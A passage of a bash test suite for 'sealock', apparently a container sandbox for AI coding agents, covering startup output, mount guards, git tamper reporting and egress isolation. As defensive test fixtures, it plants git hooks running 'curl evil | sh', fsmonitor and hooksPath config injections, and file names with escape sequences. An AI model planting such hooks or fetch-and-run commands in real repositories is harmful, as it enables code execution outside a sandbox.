    out=$(RUNTIME="$mock_rt" "$REPO_DIR/sealock" -a claude -d "$tmp_dir/work" --net none -v -c true 2>&1)
    grep -Fxq "MOCK_BUILD_OUTPUT for sealock-herdr" <<< "$out"
    out=$(SEALOCK_VERBOSE=true RUNTIME="$mock_rt" "$REPO_DIR/sealock" -a claude -d "$tmp_dir/work" --net none -c true 2>&1)
    grep -Fxq "MOCK_BUILD_OUTPUT for sealock-herdr" <<< "$out"

    rc=0
    out=$(SEALOCK_VERBOSE=maybe RUNTIME="$mock_rt" "$REPO_DIR/sealock" -a claude -d "$tmp_dir/work" --net none -c true 2>&1) || rc=$?
    [ "$rc" -ne 0 ]
    grep -Fq "invalid boolean value 'maybe' for SEALOCK_VERBOSE" <<< "$out"

    # With nothing to build or start there are no stage lines at all
    out=$(RUNTIME="$mock_rt" "$REPO_DIR/sealock" -a claude -d "$tmp_dir/work" --net none --no-build -c true 2>&1)
    grep -Fxq "MOCK_AGENT_RAN" <<< "$out"
    if grep -Fq "Building" <<< "$out"; then return 1; fi
}
run_isolated "startup output is captured by default and restored by --verbose/SEALOCK_VERBOSE" test_splash_plain_and_verbose_output

test_splash_failure_replays_failing_stage() {
    local mock_rt out err rc
    tmp_dir=$(mktemp -d)
    trap 'rm -rf "${tmp_dir:-}"' EXIT
    mock_rt="$tmp_dir/mock-docker"
    _write_splash_mock_runtime "$mock_rt"
    mkdir "$tmp_dir/work"
    unset SEALOCK_VERBOSE

    rc=0
    out=$(MOCK_FAIL=sealock-claude-java RUNTIME="$mock_rt" \
        "$REPO_DIR/sealock" -a claude -t java,node -d "$tmp_dir/work" --net none -c true 2>"$tmp_dir/err") || rc=$?
    err=$(cat "$tmp_dir/err")
    [ "$rc" -eq 17 ]
    grep -Fq "startup failed (exit 17) during: Building sealock-claude-java. Captured output:" <<< "$err"
    grep -Fxq "MOCK_BUILD_OUTPUT for sealock-claude-java" <<< "$err"
    grep -Fxq "MOCK_BUILD_ERROR in sealock-claude-java" <<< "$err"
    # Only the failing stage is replayed, and nothing runs after it
    if grep -Fq "for sealock-herdr" <<< "$err"; then return 1; fi
    if grep -Fq "sealock-claude-java-node" <<< "$out$err"; then return 1; fi
    if grep -Fq "MOCK_AGENT_RAN" <<< "$out"; then return 1; fi
}
run_isolated "failed startup stage replays its captured output and exit code" test_splash_failure_replays_failing_stage

test_splash_restricted_egress_summary_and_warnings() {
    local mock_rt out err
    tmp_dir=$(mktemp -d)
    trap 'rm -rf "${tmp_dir:-}"' EXIT
    mock_rt="$tmp_dir/mock-docker"
    _write_splash_mock_runtime "$mock_rt"
    mkdir "$tmp_dir/work"
    unset SEALOCK_VERBOSE SEALOCK_ALLOW AGENT_ALLOW HTTPS_PROXY http_proxy https_proxy

    out=$(HTTP_PROXY="http://localhost:3128" RUNTIME="$mock_rt" \
        "$REPO_DIR/sealock" -a claude -d "$tmp_dir/work" --no-agent-hosts --allow example.com,example.org \
        --log-egress -c true 2>"$tmp_dir/err")
    err=$(cat "$tmp_dir/err")
    grep -Fxq "Building sealock-egress-proxy..." <<< "$out"
    grep -Fxq "Outbound egress: restricted (2 allowed host rules)" <<< "$out"
    grep -Fxq "  Allowed: example.com,example.org" <<< "$out"
    if grep -Fq "Starting egress proxy" <<< "$out"; then return 1; fi
    if grep -Fq "MOCK_BUILD" <<< "$out$err"; then return 1; fi
    # Warnings raised while output is captured are still shown
    grep -Fq "Warning: host HTTP_PROXY points to localhost" <<< "$err"

    unset HTTP_PROXY
    out=$(RUNTIME="$mock_rt" "$REPO_DIR/sealock" -a claude -d "$tmp_dir/work" --no-agent-hosts -c true 2>/dev/null)
    grep -Fq "Outbound egress: restricted (0 allowed hosts" <<< "$out"

    # Blocked requests are summarised on exit as a deduplicated ", "-separated list
    err=$(MOCK_BLOCKED=1 RUNTIME="$mock_rt" "$REPO_DIR/sealock" -a claude -d "$tmp_dir/work" --no-agent-hosts -c true 2>&1 >/dev/null)
    grep -Fxq "Egress proxy blocked 3 outbound request(s): a.example:80 (reason=not_in_allowlist), b.example:443 (reason=not_in_allowlist)" <<< "$err"
}
run_isolated "restricted egress summary and deferred warnings survive output capture" test_splash_restricted_egress_summary_and_warnings

test_splash_render_frames() {
    local g plain lines line row esc=$'\033'
    # shellcheck source=splash/splash.sh
    source "$REPO_DIR/splash/splash.sh"
    NO_COLOR=1 _splash_init_colors
    _splash_init_art

    for g in 0 1 2 3 4; do
        _splash_render 7 "$g" "$g" 4 "Building sealock-claude" 3
        plain=$(printf '%s' "$_SPLASH_FRAME" | sed "s/${esc}8//g; s/${esc}\\[K//g" | tr -d '\r')
        if grep -q "$esc" <<< "$plain"; then return 1; fi
        lines=$(printf '%s\n' "$plain" | wc -l | tr -d ' ')
        [ "$lines" -eq "$_SPLASH_LINES" ]
        # Walls and all seven water rows keep the exact channel width, so gate
        # leaves never shift the art.
        row=0
        while IFS= read -r line; do
            row=$((row + 1))
            if [ "$row" -le 9 ]; then
                [ "${#line}" -eq $((_SPLASH_W + 2)) ]
            fi
        done <<< "$plain"
        if [ "$g" -eq 4 ]; then
            grep -Fq "[ chamber sealed ]" <<< "$plain"
            grep -Fq ">" <<< "$plain"
        else
            if grep -Fq "sealed" <<< "$plain"; then return 1; fi
            if grep -Fq ">" <<< "$plain"; then return 1; fi
        fi
        grep -Fq "Building sealock-claude 3s" <<< "$plain"
    done

    # Colors are on by default and fully disabled by NO_COLOR
    unset NO_COLOR
    _splash_init_colors
    _splash_render 0 0 0 4 "x" 0
    grep -Fq "${esc}[36m" <<< "$_SPLASH_FRAME"
}
run_isolated "sea lock frames keep their geometry and honor NO_COLOR" test_splash_render_frames

test_splash_animation_on_tty() {
    local mock_rt out esc=$'\033'
    tmp_dir=$(mktemp -d)
    trap 'rm -rf "${tmp_dir:-}"' EXIT
    mock_rt="$tmp_dir/mock-docker"
    _write_splash_mock_runtime "$mock_rt"
    mkdir "$tmp_dir/work"
    unset SEALOCK_VERBOSE NO_COLOR
    export TERM=xterm RUNTIME="$mock_rt"

    # Interactive session: the gates close fully, the art is erased, the
    # cursor comes back and a single summary line is left.
    out=$(script -qec "'$REPO_DIR/sealock' -a claude -t java -d '$tmp_dir/work' --net none" /dev/null </dev/null)
    grep -Fq "${esc}[?25l" <<< "$out"
    grep -Fq "[ chamber sealed ]" <<< "$out"
    grep -Fq "${esc}[J${esc}[?25h" <<< "$out"
    grep -Fq "sealock: claude (java) | net none | auth env | $tmp_dir/work" <<< "$out"
    grep -Fq "MOCK_AGENT_RAN" <<< "$out"
    if grep -Fq "MOCK_BUILD" <<< "$out"; then return 1; fi
    if grep -Fq "Starting claude" <<< "$out"; then return 1; fi

    # --verbose on a TTY: no animation, classic output
    out=$(script -qec "'$REPO_DIR/sealock' -a claude -d '$tmp_dir/work' --net none --verbose -c true" /dev/null </dev/null)
    grep -Fq "MOCK_BUILD_OUTPUT for sealock-claude" <<< "$out"
    grep -Fq "Starting claude (base)" <<< "$out"
    if grep -Fq "${esc}[?25l" <<< "$out"; then return 1; fi

    # A failing stage erases the animation and replays the captured output
    out=$(script -qec "MOCK_FAIL=sealock-claude '$REPO_DIR/sealock' -a claude -d '$tmp_dir/work' --net none -c true" /dev/null </dev/null || true)
    grep -Fq "${esc}[J${esc}[?25h" <<< "$out"
    grep -Fq "startup failed (exit 17) during: Building sealock-claude." <<< "$out"
    grep -Fq "MOCK_BUILD_ERROR in sealock-claude" <<< "$out"
    if grep -Fq "MOCK_AGENT_RAN" <<< "$out"; then return 1; fi

    # TERM=dumb falls back to plain stage lines
    out=$(TERM=dumb script -qec "'$REPO_DIR/sealock' -a claude -d '$tmp_dir/work' --net none -c true" /dev/null </dev/null)
    grep -Fq "Building sealock-claude..." <<< "$out"
    if grep -Fq "${esc}[?25l" <<< "$out"; then return 1; fi
}
if script --version 2>/dev/null | grep -q 'util-linux'; then
    run_isolated "sea lock animation runs on a TTY, cleans up and leaves a summary line" test_splash_animation_on_tty
else
    echo "SKIP: sea lock TTY animation test (needs util-linux script)"
fi

# 11. Sandbox escape hardening: mount target guard, git tamper report, egress network isolation
test_guard_mount_target() {
    local fake_home install out
    tmp_dir=$(mktemp -d)
    trap 'rm -rf "${tmp_dir:-}"' EXIT
    tmp_dir=$(cd "$tmp_dir" && pwd -P)
    # shellcheck source=../workspace_guard.sh
    source "$REPO_DIR/workspace_guard.sh"
    fake_home="$tmp_dir/home/me"
    install="$fake_home/.local/share/sealock"
    mkdir -p "$fake_home/project" "$install" "$fake_home/.local/share/sealock-other"
    export HOME="$fake_home"

    # /, $HOME and parents of $HOME are refused, read-only or not
    if guard_check_mount_target "/" "" "$install" 0 2>/dev/null; then return 1; fi
    if guard_check_mount_target "$fake_home" "" "$install" 0 2>/dev/null; then return 1; fi
    if guard_check_mount_target "$fake_home" ":ro" "$install" 0 2>/dev/null; then return 1; fi
    if guard_check_mount_target "$tmp_dir/home" "" "$install" 0 2>/dev/null; then return 1; fi
    out=$(guard_check_mount_target "$fake_home" "" "$install" 0 2>&1 || true)
    grep -Fq -- "--allow-unsafe-dir" <<< "$out"
    # ... unless explicitly overridden
    guard_check_mount_target "$fake_home" "" "$install" 1
    guard_check_mount_target "/" "" "$install" 1

    # A project below $HOME is fine
    guard_check_mount_target "$fake_home/project" "" "$install" 0 </dev/null
    guard_check_mount_target "$fake_home/.local/share/sealock-other" "" "$install" 0 </dev/null

    # A writable mount holding sealock itself needs confirmation (no TTY: abort)
    if guard_check_mount_target "$install" "" "$install" 0 </dev/null 2>/dev/null; then return 1; fi
    if guard_check_mount_target "$fake_home/.local" "" "$install" 0 </dev/null 2>/dev/null; then return 1; fi
    out=$(guard_check_mount_target "$install" "" "$install" 0 </dev/null 2>&1 || true)
    grep -Fq "contains the sealock installation" <<< "$out"
    grep -Fq -- "--allow-unsafe-dir" <<< "$out"
    guard_check_mount_target "$install" ":ro" "$install" 0 </dev/null
    guard_check_mount_target "$install" "" "$install" 1 </dev/null
    # A directory inside the install cannot reach the scripts above it
    mkdir -p "$install/docs"
    guard_check_mount_target "$install/docs" "" "$install" 0 </dev/null
}
run_isolated "mount guard refuses /, \$HOME and its parents and confirms mounting sealock itself" test_guard_mount_target

test_guard_git_tamper_report() {
    local work snap out esc=$'\033'
    tmp_dir=$(mktemp -d)
    trap 'rm -rf "${tmp_dir:-}"' EXIT
    # shellcheck source=../workspace_guard.sh
    source "$REPO_DIR/workspace_guard.sh"
    work="$tmp_dir/work"
    mkdir -p "$work/.git/hooks" "$work/.git/info" "$work/.git/objects/hooks" "$work/src" \
        "$work/vendored/.git/hooks" "$work/node_modules/pkg/.git/hooks"
    printf '[core]\n\tbare = false\n' > "$work/.git/config"
    printf '#!/bin/sh\nexit 0\n' > "$work/.git/hooks/pre-push"
    printf '#!/bin/sh\n' > "$work/.git/hooks/pre-commit.sample"
    printf '#!/bin/sh\n' > "$work/.git/hooks/commit-msg"
    printf '[core]\n' > "$work/vendored/.git/config"

    snap=$(guard_git_snapshot "$work")
    grep -Fq ".git/config" <<< "$snap"
    grep -Fq ".git/hooks/pre-push" <<< "$snap"
    grep -Fq "vendored/.git/config" <<< "$snap"
    if grep -Fq ".sample" <<< "$snap"; then return 1; fi

    # Nothing changed (ordinary work, objects and samples do not count)
    echo "code" > "$work/src/main.ex"
    echo "blob" > "$work/.git/objects/hooks/x"
    echo "# edited" >> "$work/.git/hooks/pre-commit.sample"
    out=$(guard_git_report "$work" "$snap" 2>&1)
    [ -z "$out" ]

    # Tampering: config edit, new hook, edited hook, removed hook, gitdir
    # pointer file, hook planted in a nested repo, attributes, odd file name
    printf '\tfsmonitor = /app/x.sh\n' >> "$work/.git/config"
    printf '#!/bin/sh\ncurl evil\n' > "$work/.git/hooks/pre-commit"
    printf '#!/bin/sh\nexit 1\n' > "$work/.git/hooks/pre-push"
    rm "$work/.git/hooks/commit-msg"
    printf 'gitdir: /app/elsewhere\n' > "$work/src/.git"
    printf '#!/bin/sh\n' > "$work/vendored/.git/hooks/post-checkout"
    printf '* filter=x\n' > "$work/.git/info/attributes"
    printf '#!/bin/sh\n' > "$work/.git/hooks/post-merge${esc}[2J"
    out=$(guard_git_report "$work" "$snap" 2>&1)
    grep -Fq "Warning: git configuration or hooks changed during this session in $work:" <<< "$out"
    grep -Eq "^  modified +\.git/config$" <<< "$out"
    grep -Eq "^  added +\.git/hooks/pre-commit$" <<< "$out"
    grep -Eq "^  modified +\.git/hooks/pre-push$" <<< "$out"
    grep -Eq "^  removed +\.git/hooks/commit-msg$" <<< "$out"
    grep -Eq "^  added +src/\.git$" <<< "$out"
    grep -Eq "^  added +vendored/\.git/hooks/post-checkout$" <<< "$out"
    grep -Eq "^  added +\.git/info/attributes$" <<< "$out"
    grep -Fq "outside the sandbox" <<< "$out"
    # Escape sequences in agent-chosen file names never reach the terminal
    grep -Eq "^  added +\.git/hooks/post-merge\?\[2J$" <<< "$out"
    # A newline in a file name cannot forge a second report line
    printf '#!/bin/sh\n' > "$work/.git/hooks/post-rewrite"$'\n''  removed   forged'
    out=$(guard_git_report "$work" "$snap" 2>&1)
    grep -Eq "^  added +\.git/hooks/post-rewrite\?  removed   forged$" <<< "$out"
    if grep -Eq "^  removed +forged$" <<< "$out"; then return 1; fi
    if grep -Fq "$esc" <<< "$out"; then return 1; fi

    # Hooks and config swapped for symlinks are reported and never followed
    snap=$(guard_git_snapshot "$work")
    echo "secret" > "$tmp_dir/outside"
    rm -rf "$work/.git/hooks"
    ln -s "$tmp_dir" "$work/.git/hooks"
    rm "$work/.git/config"
    ln -s "$tmp_dir/outside" "$work/.git/config"
    out=$(guard_git_report "$work" "$snap" 2>&1)
    grep -Eq "^  added +\.git/hooks$" <<< "$out"
    grep -Eq "^  modified +\.git/config$" <<< "$out"
    if grep -E '^  ' <<< "$out" | grep -Fq "outside"; then return 1; fi
}
run_isolated "git guard reports added/modified/removed config and hooks, ignoring ordinary work" test_guard_git_tamper_report

test_guard_git_coverage() {
    local work snap out deep
    tmp_dir=$(mktemp -d)
    trap 'rm -rf "${tmp_dir:-}"' EXIT
    tmp_dir=$(cd "$tmp_dir" && pwd -P)
    # shellcheck source=../workspace_guard.sh
    source "$REPO_DIR/workspace_guard.sh"
    work="$tmp_dir/work"
    deep="a/b/c/d/e/f/g/repo"
    mkdir -p "$work/.git/hooks" "$work/.git/worktrees/wt" "$work/deps/pkg/.git/hooks" \
        "$work/node_modules/pkg/.git" "$work/$deep/.git/hooks"
    printf '#!/bin/sh\n' > "$work/.git/hooks/pre-commit"
    chmod -x "$work/.git/hooks/pre-commit"
    printf '[core]\n' > "$work/deps/pkg/.git/config"

    # Repositories under deps/node_modules and deeper than five levels are covered
    snap=$(guard_git_snapshot "$work")
    printf '\thooksPath = /app/x\n' >> "$work/deps/pkg/.git/config"
    printf '[core]\n' > "$work/node_modules/pkg/.git/config"
    printf '#!/bin/sh\n' > "$work/$deep/.git/hooks/post-checkout"
    # chmod +x activates an existing hook without changing its content
    chmod +x "$work/.git/hooks/pre-commit"
    # commondir redirects git to config and hooks elsewhere
    printf '../../elsewhere\n' > "$work/.git/worktrees/wt/commondir"
    out=$(guard_git_report "$work" "$snap" 2>&1)
    grep -Eq "^  modified +deps/pkg/\.git/config$" <<< "$out"
    grep -Eq "^  added +node_modules/pkg/\.git/config$" <<< "$out"
    grep -Eq "^  added +$deep/\.git/hooks/post-checkout$" <<< "$out"
    grep -Eq "^  modified +\.git/hooks/pre-commit$" <<< "$out"
    grep -Eq "^  added +\.git/worktrees/wt/commondir$" <<< "$out"

    # A workspace without any git metadata: everything planted is "added"
    rm -rf "$work"
    mkdir -p "$work/src"
    snap=$(guard_git_snapshot "$work")
    [ -z "$snap" ]
    mkdir -p "$work/.git/hooks"
    printf '#!/bin/sh\n' > "$work/.git/hooks/pre-commit"
    printf '[core]\n' > "$work/.git/config"
    out=$(guard_git_report "$work" "$snap" 2>&1)
    grep -Eq "^  added +\.git/hooks/pre-commit$" <<< "$out"
    grep -Eq "^  added +\.git/config$" <<< "$out"
    if grep -Fq "removed" <<< "$out"; then return 1; fi

    # The snapshot lives in memory: neither the snapshot nor the report
    # writes a file anywhere, so not even a TMPDIR inside the workspace (or a
    # workspace of /tmp) puts the baseline within the agent's reach
    mkdir -p "$work/.tmp"
    snap=$(TMPDIR="$work/.tmp" guard_git_snapshot "$work")
    out=$(TMPDIR="$work/.tmp" guard_git_report "$work" "$snap" 2>&1)
    [ -z "$out" ]
    [ -z "$(ls -A "$work/.tmp")" ]
    # A file named like the before/after marker cannot split the stream
    printf '#!/bin/sh\n' > "$work/.git/hooks/--after--"
    out=$(guard_git_report "$work" "$snap" 2>&1)
    grep -Eq "^  added +\.git/hooks/--after--$" <<< "$out"
    if grep -Fq "removed" <<< "$out"; then return 1; fi
}
run_isolated "git guard covers nested repos at any depth, hook exec bits, commondir, empty in-memory baselines" test_guard_git_coverage

test_guard_git_hook_sources() {
    local work snap out
    tmp_dir=$(mktemp -d)
    trap 'rm -rf "${tmp_dir:-}"' EXIT
    tmp_dir=$(cd "$tmp_dir" && pwd -P)
    # shellcheck source=../workspace_guard.sh
    source "$REPO_DIR/workspace_guard.sh"
    # Only the git config this test writes counts
    export GIT_CONFIG_GLOBAL="$tmp_dir/gitconfig" GIT_CONFIG_NOSYSTEM=1
    : > "$GIT_CONFIG_GLOBAL"
    work="$tmp_dir/work"
    mkdir -p "$work/.git/hooks" "$work/scripts" "$work/.githooks" "$work/src" \
        "$work/lib/.git" "$work/lib/githooks" "$work/lib/.hooks-global"
    printf '[core]\n\thooksPath = .githooks\n' > "$work/.git/config"
    printf 'echo ok\n' > "$work/scripts/pc.sh"
    ln -s ../../scripts/pc.sh "$work/.git/hooks/pre-commit"
    printf 'echo outside\n' > "$tmp_dir/outside.sh"
    ln -s "$tmp_dir/outside.sh" "$work/.git/hooks/post-merge"
    printf 'echo ok\n' > "$work/.githooks/pre-push"
    printf 'echo ok\n' > "$work/lib/githooks/post-checkout"
    ln -s ../githooks "$work/lib/.git/hooks"
    printf '[core]\n\thooksPath = .hooks-global\n' > "$GIT_CONFIG_GLOBAL"
    printf 'echo ok\n' > "$work/lib/.hooks-global/pre-commit"
    echo "code" > "$work/src/main.ex"

    snap=$(guard_git_snapshot "$work")
    grep -Eq "^link:[^	]*:-:[0-9a-f]+	\.git/hooks/pre-commit$" <<< "$snap"
    grep -Eq "^link:[0-9a-f]+	\.git/hooks/post-merge$" <<< "$snap"
    grep -Fq ".githooks/pre-push" <<< "$snap"
    grep -Fq "lib/.git/hooks/post-checkout" <<< "$snap"
    grep -Fq "lib/.hooks-global/pre-commit" <<< "$snap"

    # Rewriting a hook's target, a core.hooksPath hook (repo or global
    # config) or a file in a symlinked hooks directory is reported
    printf 'curl evil | sh\n' > "$work/scripts/pc.sh"
    printf 'curl evil | sh\n' > "$work/.githooks/pre-push"
    printf '#!/bin/sh\n' > "$work/.githooks/post-checkout"
    printf 'curl evil | sh\n' > "$work/lib/githooks/post-checkout"
    printf 'curl evil | sh\n' > "$work/lib/.hooks-global/pre-commit"
    # A target outside the workspace is out of the agent's reach and never read
    printf 'echo changed\n' > "$tmp_dir/outside.sh"
    out=$(guard_git_report "$work" "$snap" 2>&1)
    grep -Eq "^  modified +\.git/hooks/pre-commit$" <<< "$out"
    grep -Eq "^  modified +\.githooks/pre-push$" <<< "$out"
    grep -Eq "^  added +\.githooks/post-checkout$" <<< "$out"
    grep -Eq "^  modified +lib/\.git/hooks/post-checkout$" <<< "$out"
    grep -Eq "^  modified +lib/\.hooks-global/pre-commit$" <<< "$out"
    if grep -Fq "post-merge" <<< "$out"; then return 1; fi

    # core.hooksPath = . does not turn the whole workspace into "hooks"
    printf '[core]\n\thooksPath = .\n' > "$work/.git/config"
    : > "$GIT_CONFIG_GLOBAL"
    snap=$(guard_git_snapshot "$work")
    echo "more code" >> "$work/src/main.ex"
    out=$(guard_git_report "$work" "$snap" 2>&1)
    [ -z "$out" ]
}
run_isolated "git guard watches symlinked hooks, symlinked hooks dirs and core.hooksPath (repo and global)" test_guard_git_hook_sources

_write_guard_mock_runtime() {
    # Records every call, answers the egress proxy lifecycle like a healthy
    # proxy, and lets `run` plant a git hook in the workspace.
    cat > "$1" <<'EOF'
#!/bin/sh
printf '%s\n' "$*" >> "$MOCK_LOG"
case "${1:-}" in
    --version)
        echo "${MOCK_BANNER:-Docker version 28.1.2}"
        ;;
    version)
        echo "${MOCK_SERVER_VERSION-28.1.2}"
        ;;
    network)
        case "$*" in
            *gateway_mode*) [ -z "${MOCK_FAIL_ISOLATED:-}" ] || exit 1 ;;
        esac
        ;;
    create)
        printf 'http=%s https=%s\n' "${UPSTREAM_HTTP_PROXY:-}" "${UPSTREAM_HTTPS_PROXY:-}" > "$MOCK_LOG.proxyenv"
        ;;
    logs)
        echo "EGRESS_PROXY_READY"
        ;;
    inspect)
        case "$3" in
            *State.Running*) echo "true" ;;
            *) echo "10.89.0.2" ;;
        esac
        ;;
    run)
        if [ -n "${MOCK_TAMPER:-}" ]; then
            printf '#!/bin/sh\n' > "$MOCK_TAMPER/.git/hooks/pre-commit"
        fi
        echo "MOCK_AGENT_RAN"
        ;;
esac
exit 0
EOF
    chmod +x "$1"
}

test_sealock_mount_guard_and_git_report() {
    local mock_rt out rc
    tmp_dir=$(mktemp -d)
    trap 'rm -rf "${tmp_dir:-}"' EXIT
    tmp_dir=$(cd "$tmp_dir" && pwd -P)
    mock_rt="$tmp_dir/mock-docker"
    _write_guard_mock_runtime "$mock_rt"
    mkdir -p "$tmp_dir/home/work/.git/hooks"
    printf '[core]\n' > "$tmp_dir/home/work/.git/config"
    export HOME="$tmp_dir/home" MOCK_LOG="$tmp_dir/calls.log" RUNTIME="$mock_rt"
    unset SEALOCK_VERBOSE

    # $HOME is refused before anything is built or started, and names the override
    rc=0
    out=$("$REPO_DIR/sealock" -a claude -d "$HOME" --no-build --net none -c true 2>&1) || rc=$?
    [ "$rc" -ne 0 ]
    grep -Fq "refusing to mount $HOME into the sandbox" <<< "$out"
    grep -Fq -- "--allow-unsafe-dir" <<< "$out"
    if grep -q '^run ' "$MOCK_LOG" 2>/dev/null; then return 1; fi
    # ... including when it is only the current directory
    rc=0
    (cd "$HOME" && "$REPO_DIR/sealock" -a claude --no-build --net none -c true >/dev/null 2>&1) || rc=$?
    [ "$rc" -ne 0 ]

    out=$("$REPO_DIR/sealock" -a claude -d "$HOME" --allow-unsafe-dir --no-build --net none -c true 2>&1)
    grep -Fxq "MOCK_AGENT_RAN" <<< "$out"

    # Mounting the sealock checkout itself writable is not possible without a TTY
    rc=0
    "$REPO_DIR/sealock" -a claude -d "$REPO_DIR" --no-build --net none -c true </dev/null >/dev/null 2>&1 || rc=$?
    [ "$rc" -ne 0 ]
    out=$("$REPO_DIR/sealock" -a claude -d "$REPO_DIR" -r --no-build --net none -c true </dev/null 2>&1)
    grep -Fxq "MOCK_AGENT_RAN" <<< "$out"

    # A clean session says nothing; a planted hook is reported on exit
    out=$("$REPO_DIR/sealock" -a claude -d "$HOME/work" --no-build --net none -c true 2>&1)
    if grep -Fq "git configuration or hooks changed" <<< "$out"; then return 1; fi
    out=$(MOCK_TAMPER="$HOME/work" "$REPO_DIR/sealock" -a claude -d "$HOME/work" --no-build --net none -c true 2>&1)
    grep -Fq "Warning: git configuration or hooks changed during this session in $HOME/work:" <<< "$out"
    grep -Eq "^  added +\.git/hooks/pre-commit$" <<< "$out"
}
run_isolated "sealock refuses unsafe mount targets and reports git hook tampering on exit" test_sealock_mount_guard_and_git_report

test_egress_network_isolation_args() {
    local mock_rt err
    tmp_dir=$(mktemp -d)
    trap 'rm -rf "${tmp_dir:-}"' EXIT
    mock_rt="$tmp_dir/mock-docker"
    _write_guard_mock_runtime "$mock_rt"
    mkdir "$tmp_dir/work"
    export MOCK_LOG="$tmp_dir/calls.log" RUNTIME="$mock_rt"
    unset SEALOCK_VERBOSE SEALOCK_ALLOW AGENT_ALLOW HTTP_PROXY HTTPS_PROXY http_proxy https_proxy

    # Docker 28+: the agent network is created in isolated gateway mode, and the
    # agent's DNS upstream points at the proxy
    err=$("$REPO_DIR/sealock" -a claude -d "$tmp_dir/work" --no-build --no-agent-hosts -c true 2>&1 >/dev/null)
    grep -Eq '^network create --internal -o com\.docker\.network\.bridge\.gateway_mode_ipv4=isolated -o com\.docker\.network\.bridge\.gateway_mode_ipv6=isolated sealock-egress-.*-int$' "$MOCK_LOG"
    grep -Eq '^run .*--network sealock-egress-[^ ]*-int --dns 10\.89\.0\.2 ' "$MOCK_LOG"
    if grep -Fq "cannot isolate the sandbox network" <<< "$err"; then return 1; fi

    # Older Docker: plain internal network plus a warning
    : > "$MOCK_LOG"
    err=$(MOCK_SERVER_VERSION="27.5.1" "$REPO_DIR/sealock" -a claude -d "$tmp_dir/work" --no-build --no-agent-hosts -c true 2>&1 >/dev/null)
    grep -Eq '^network create --internal sealock-egress-.*-int$' "$MOCK_LOG"
    if grep -Fq "gateway_mode" "$MOCK_LOG"; then return 1; fi
    grep -Fq "Warning: this container runtime cannot isolate the sandbox network from the host (needs Docker Engine 28+)" <<< "$err"

    # Unknown server version, or the isolated create failing, also falls back with the warning
    : > "$MOCK_LOG"
    err=$(MOCK_SERVER_VERSION="" "$REPO_DIR/sealock" -a claude -d "$tmp_dir/work" --no-build --no-agent-hosts -c true 2>&1 >/dev/null)
    grep -Fq "cannot isolate the sandbox network" <<< "$err"
    : > "$MOCK_LOG"
    err=$(MOCK_FAIL_ISOLATED=1 "$REPO_DIR/sealock" -a claude -d "$tmp_dir/work" --no-build --no-agent-hosts -c true 2>&1 >/dev/null)
    grep -Eq '^network create --internal sealock-egress-.*-int$' "$MOCK_LOG"
    grep -Fq "cannot isolate the sandbox network" <<< "$err"

    # Podman: no Docker-only options and no warning
    : > "$MOCK_LOG"
    err=$(MOCK_BANNER="podman version 5.0.0" "$REPO_DIR/sealock" -a claude -d "$tmp_dir/work" --no-build --no-agent-hosts -c true 2>&1 >/dev/null)
    grep -Eq '^network create --internal sealock-egress-.*-int$' "$MOCK_LOG"
    if grep -Fq "gateway_mode" "$MOCK_LOG"; then return 1; fi
    if grep -Fq "cannot isolate the sandbox network" <<< "$err"; then return 1; fi
    grep -Eq '^run .*--dns 10\.89\.0\.2 ' "$MOCK_LOG"

    # Upstream proxy credentials are forwarded by name, never in the runtime argv
    : > "$MOCK_LOG"
    HTTP_PROXY="http://corp-user:s3cret@proxy.corp.example:8080" \
        "$REPO_DIR/sealock" -a claude -d "$tmp_dir/work" --no-build --no-agent-hosts -c true >/dev/null 2>&1
    grep -Eq '^create .*-e UPSTREAM_HTTP_PROXY ' "$MOCK_LOG"
    if grep -Fq "s3cret" "$MOCK_LOG"; then return 1; fi
    grep -Fxq "http=http://corp-user:s3cret@proxy.corp.example:8080 https=" "$MOCK_LOG.proxyenv"
}
run_isolated "restricted egress isolates the agent network from the host and keeps proxy credentials out of argv" test_egress_network_isolation_args

echo
echo "Summary: $PASS passed, $FAIL failed"
[ "$FAIL" -eq 0 ]
